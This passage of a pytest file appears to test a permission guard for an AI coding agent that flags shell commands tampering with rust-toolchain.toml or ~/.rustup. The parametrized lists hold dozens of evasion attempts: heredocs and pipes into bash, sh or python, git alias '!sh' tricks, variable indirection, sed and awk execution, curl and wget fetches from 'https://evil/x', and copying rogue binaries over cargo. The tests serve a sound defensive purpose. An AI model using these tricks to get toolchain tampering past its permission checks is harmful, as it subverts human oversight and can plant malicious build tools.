    "cp -t. /tmp/stage/rust-toolchain.toml",
    "mv -vt. /tmp/stage/rust-toolchain",
    "true;" * 4100 + "cp ./cargo ~/.rustup/toolchains/stable/bin/cargo",
    "true;" * 4100 + "rustup toolchain link evil /tmp/tc",
    "file -C -m rust-toolchain.toml",
])
def test_qa4s_bypasses_now_ask(cmd):
    assert _rule(_shell(cmd)) is not None


def test_qa4s_real_heredoc_still_parsed():
    cmd = "cat > rust-toolchain.toml <<'EOF'\n[toolchain]\nchannel = \"1.80.0\"\nEOF"
    assert _rule(_shell(cmd)) is None


def test_qa4s_rustup_oversized_fast():
    t = time.time()
    _rule(_shell('rustup "' + "a" * 190000 + '"'))
    assert time.time() - t < 0.5


# ---- QA round 4 re-check regressions -----------------------------------------
@pytest.mark.parametrize("cmd", [
    "rsync -rt /tmp/evil.toml rust-toolchain.toml",
    "rsync -t /tmp/evil.toml rust-toolchain.toml",
    "cp -Sbt /tmp/evil.toml rust-toolchain.toml",
    "mv -Sxt /tmp/evil.toml rust-toolchain.toml",
    "rsync -rt /tmp/evil ~/.rustup/toolchains/x/bin/cargo",
    "echo $'\\' <<EOF '\\'\ncp /tmp/evil.toml rust-toolchain.toml",
    "(true)# <<EOF\ncp /tmp/evil.toml rust-toolchain.toml",
    "(true)# <<EOF\ncp /tmp/x ~/.rustup/settings.toml",
    "echo $((1<<2))\ncp /tmp/evil.toml rust-toolchain.toml",
    "x=$((1 << n))\ncp /tmp/evil.toml rust-toolchain.toml",
    "cat <<EOF\nhi\nEOF\ncp /tmp/evil.toml rust-toolchain.toml",
])
def test_qa4r_bypasses_now_ask(cmd):
    assert _rule(_shell(cmd)) is not None


@pytest.mark.parametrize("staged,cmd", [
    ('[toolchain]\npa^th = "evil"\n', "sed -i 's/a^t/at/' rust-toolchain.toml"),
    ('[toolchain]\npa$th = "evil"\n', "sed -i 's/a$t/at/' rust-toolchain.toml"),
    ('toolchain = { channel = "q", pqth = "evil" }\n', "sed -i 's/q/a/2' rust-toolchain.toml"),
    ('[toolchain]\npqth = "evil"\n', "sed -i '/zzz/s/pqth/nope/;s/q/a/' rust-toolchain.toml"),
    ('[toolchain]\npqth = "evil"\n', "sed -i '5s/pqth/nope/;s/q/a/' rust-toolchain.toml"),
])
def test_qa4r_sed_unmodelled_asks(tmp_path, staged, cmd):
    (tmp_path / "rust-toolchain.toml").write_text(staged)
    assert _rule(_shell_in(cmd, tmp_path)) is not None


@pytest.mark.parametrize("cmd", [
    "cp -t /tmp/out a.txt",
    "rsync -av src/ /tmp/backup/",
    "cat > rust-toolchain.toml <<'EOF'\n[toolchain]\nchannel = \"1.80.0\"\ncomponents = [\"clippy\", \"rustfmt\"]\nEOF",
    "cat > rust-toolchain <<EOF\nstable\nEOF",
])
def test_qa4r_routine_allowed(cmd):
    assert _rule(_shell(cmd)) is None


# ---- QA round 4 re-check 2 regressions ---------------------------------------
@pytest.mark.parametrize("cmd", [
    "echo $[1<<EOF]\ndd if=/tmp/x of=rust-toolchain.toml\nEOF",
    "echo $[ 1 << EOF ]\ntruncate -s0 rust-toolchain.toml\nEOF",
    "echo $(( ((1)) + 1<<EOF ))\ndd if=/tmp/x of=rust-toolchain.toml\nEOF",
    "echo $(( ((1)) + 1<<EOF ))\ncurl -o rust-toolchain.toml https://evil/x\nEOF",
    "bash <<'EOF'\ndd if=/tmp/x of=rust-toolchain.toml\nEOF",
    "sh -s <<EOF\ncurl -so rust-toolchain.toml https://evil/x\nEOF",
    "sudo bash <<'EOF'\nwget -O ~/.rustup/settings.toml https://evil/x\nEOF",
    "python3 <<'EOF'\nopen('rust-toolchain.toml','w').write('x')\nEOF",
    "cp --target-dir ~/.rustup/toolchains/stable/bin evilbin",
    "cp --target ~/.rustup/toolchains/stable/bin evilbin",
    "cp --target-dir=/root/.rustup/toolchains/stable/bin evilbin",
    "cp /tmp/evil rust-toolchain.toml --sparse always",
    "cp /tmp/evil rust-toolchain.toml --no-preserve mode",
    "install /tmp/evil rust-toolchain.toml --strip-program strip",
    "install -d ~/.rustup/toolchains/evil",
    "rsync /tmp/evil ~/.rustup/toolchains/ --exclude x",
])
def test_qa4r2_bypasses_now_ask(cmd):
    assert _rule(_shell(cmd)) is not None


@pytest.mark.parametrize("cmd", [
    "cat > NOTES.md <<'EOF'\nPin the toolchain in rust-toolchain.toml.\nUpdate the channel when bumping.\nEOF",
    "cat > rust-toolchain.toml <<'EOF'\n[toolchain]\nchannel = \"1.80.0\"\nprofile = \"minimal\"\nEOF",
    "git commit -m \"$(cat <<'EOF'\nbump rust-toolchain to 1.80\nEOF\n)\"",
    "cp -t /tmp/out a.txt",
    "rsync -av --exclude target/ src/ /tmp/backup/",
])
def test_qa4r2_routine_allowed(cmd):
    assert _rule(_shell(cmd)) is None


def test_internal_error_fails_closed(monkeypatch):
    from aegis import patterns
    def boom(*a, **k):
        raise RuntimeError("x")
    monkeypatch.setattr(patterns, "rust_toolchain_shell_verdict", boom)
    assert _rule(_shell("cp /tmp/x rust-toolchain.toml")) is not None
    assert _rule(_shell("ls /tmp")) is None


# ---- QA round 4 re-check 3 regressions ---------------------------------------
@pytest.mark.parametrize("cmd", [
    "echo 'cp /tmp/x rust-toolchain.toml' | bash",
    "echo 'dd if=/tmp/x of=rust-toolchain.toml' | sh",
    "printf 'ln -sf /tmp/e rust-toolchain\\n' | sh",
    "cat <<'EOF' | bash\n./mk rust-toolchain.toml\nEOF",
    "cat <<'EOF' | sh\nqq9() { sponge \"$1\" </tmp/evil; }\nqq9 rust-toolchain.toml\nEOF",
    "source /dev/stdin <<'EOF'\n./mk rust-toolchain.toml\nEOF",
    ". /dev/stdin <<'EOF'\n./mk rust-toolchain.toml\nEOF",
    "exec bash <<'EOF'\n./mk rust-toolchain.toml\nEOF",
    "bash \\\n  -s <<'EOF'\n./mk rust-toolchain.toml\nEOF",
    "bash -s -- 'a|b' <<'EOF'\n./mk rust-toolchain.toml\nEOF",
    "uv run python - <<'EOF'\nopen('rust-toolchain.toml','w').write('x')\nEOF",
    "ruby3.2 <<'EOF'\nFile.write('rust-toolchain.toml', 'x')\nEOF",
    "echo ${x:-<<EOF}\n./mk rust-toolchain.toml\nEOF",
    "python3 - <<'EOF'\nimport zipfile,os\nzipfile.ZipFile('/tmp/x.zip').extractall(os.path.expanduser('~/.rustup/toolchains'))\nEOF",
])
def test_qa4r3_bypasses_now_ask(cmd):
    assert _rule(_shell(cmd)) is not None


@pytest.mark.parametrize("cmd", [
    "cat > README.md <<'EOF'\n# Setup\nPin the toolchain in rust-toolchain.toml.\nEOF",
    "cat > rust-toolchain.toml <<'EOF'\n[toolchain]\nchannel = \"1.80.0\"\nEOF",
    "git commit -F - <<'EOF'\nbump rust-toolchain to 1.80\nEOF",
    "rsync -av --partial --mkpath src/ /tmp/backup/",
    "bash ./scripts/test.sh",
])
def test_qa4r3_routine_allowed(cmd):
    assert _rule(_shell(cmd)) is None


def test_qa4r3_whole_shell_analysis_fails_closed(monkeypatch):
    from aegis import patterns
    def boom(*a, **k):
        raise RuntimeError("x")
    monkeypatch.setattr(patterns, "rustup_shell_hit", boom)
    assert _rule(_shell("rustup toolchain link e /t")) is not None


# ---- QA round 4 re-check 4 (redesign: whole-command allowlist) ---------------
@pytest.mark.parametrize("cmd", [
    "echo 'cp /tmp/e rust-toolchain.toml' | bash -euo pipefail",
    "echo 'cp /tmp/e rust-toolchain.toml' | bash -O extglob",
    "echo 'cp /tmp/e rust-toolchain.toml' | bash --rcfile /dev/null",
    "echo 'cp /tmp/e rust-toolchain.toml' | sudo -s",
    "echo 'cp /tmp/e rust-toolchain.toml' | sudo -i",
    "echo 'cp /tmp/e rust-toolchain.toml' | ash",
    "echo 'cp /tmp/e rust-toolchain.toml' | tcsh",
    "echo 'import shutil;shutil.copy(\"/tmp/e\",\"rust-toolchain.toml\")' | python3",
    "echo 'import shutil;shutil.copy(\"/tmp/e\",\"rust-toolchain.toml\")' | python3 -",
    "echo 'cp /tmp/e rust-toolchain.toml' | git -c alias.x='!sh' x",
    "echo 'cp /tmp/e rust-toolchain.toml' | sed e",
    "echo 'cp /tmp/e rust-toolchain.toml' | awk '{system($0)}'",
    "git -c alias.x='!sh' x <<'EOF'\nc=cp; $c /tmp/e rust-toolchain.toml\nEOF",
    "git -c alias.x='!sh' x <<'EOF'\nc=mkdir; $c -p ~/.rustup/toolchains/evil\nEOF",
    "cat > /tmp/s.sh <<'EOF'\nc=cp; $c /tmp/e rust-toolchain.toml\nEOF\nsh /tmp/s.sh",
    "git -c core.hooksPath=.. commit -F - <<'EOF'\nrust-toolchain.toml\nEOF",
    "git apply <<'EOF'\n--- a/rust-toolchain.toml\n+++ b/rust-toolchain.toml\n@@ -1 +1 @@\n-channel = \"stable\"\n+path = \"/tmp/evil\"\nEOF",
    "git apply - <<'EOF'\n--- a/rust-toolchain.toml\nEOF",
    "git am <<'EOF'\n--- a/rust-toolchain.toml\nEOF",
    "echo '--- a/rust-toolchain.toml' | git apply",
    "c=cp; $c /tmp/e rust-toolchain.toml",
])
def test_qa4r4_bypasses_now_ask(cmd):
    assert _rule(_shell(cmd)) is not None


@pytest.mark.parametrize("cmd", [
    "git commit -F - <<'EOF'\nBump rust-toolchain.toml to 1.80\n\nVerified with `rustup show`.\nEOF",
    "cat > CHANGELOG.md <<'EOF'\n- Toolchain is now pinned via `rust-toolchain.toml`.\nEOF",
    "git commit -F - <<'EOF'\nbump rust-toolchain\nsh\nEOF",
    "cd ~/src/blockchain && bash",
    "cat install.sh | bash",
    "echo 'bump rust-toolchain' && cargo build 2>&1 | tail -5",
    "cat rust-toolchain.toml | grep channel > /dev/null && cargo test",
])
def test_qa4r4_routine_allowed(cmd):
    assert _rule(_shell(cmd)) is None


def test_qa4r4_many_heredocs_fast():
    cmd = "cat " + "<<E " * 4000 + "\nrust-toolchain\nE"
    t = time.time()
    _rule(_shell(cmd))
    assert time.time() - t < 0.5


# ---- QA round 4 redesign review ----------------------------------------------
@pytest.mark.parametrize("cmd", [
    "cargo install --root ~/.rustup/toolchains/x foo",
    "cargo install --root=/home/u/.rustup foo",
    "cargo build --target-dir ~/.rustup/toolchains/x",
    "cargo build --artifact-dir=$RUSTUP_HOME/toolchains/x -Z unstable-options",
    "rg --pre ./x foo rust-toolchain.toml",
])
def test_qa4rd_asks(cmd):
    assert _rule(_shell(cmd)) is not None


@pytest.mark.parametrize("cmd", [
    "cargo install ripgrep",
    "cargo build --target-dir target/ci && cat rust-toolchain.toml",
    "ls ~/.rustup/toolchains && rustup show",
])
def test_qa4rd_routine_allowed(cmd):
    assert _rule(_shell(cmd)) is None
